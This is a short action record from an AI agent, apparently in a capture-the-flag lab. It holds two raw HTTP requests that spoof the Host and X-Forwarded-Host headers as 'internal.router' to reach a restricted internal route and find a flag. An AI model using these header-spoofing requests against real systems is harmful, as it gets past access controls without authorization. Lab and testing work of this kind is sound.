# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_tool_params_group":[{"identifier":"hit_devices_status","params":{"max-body-size":4096,"packet":"GET /devices/wifi_chipset/status HTTP/1.1\r\nHost: internal.router\r\nUser-Agent: curl/7.74.0\r\nAccept: */*\r\nConnection: close\r\n\r\n","redirect-times":0,"save-packet":true,"timeout":10},"reason":"直接访问内部路由 /devices/wifi_chipset/status 带 Host: internal.router, 看是否 200 并返回 flag","tool_name":"do_http_request"},{"identifier":"hit_devices_forwarded_host","params":{"max-body-size":4096,"packet":"GET /devices/wifi_chipset/status HTTP/1.1\r\nHost: 127.0.0.1:33068\r\nX-Forwarded-Host: internal.router\r\nUser-Agent: curl/7.74.0\r\nAccept: */*\r\nConnection: close\r\n\r\n","redirect-times":0,"save-packet":true,"timeout":10},"reason":"用 X-Forwarded-Host: internal.router 变体访问同一内部路由","tool_name":"do_http_request"}],"identifier":"hit_internal_route_batch"}
```

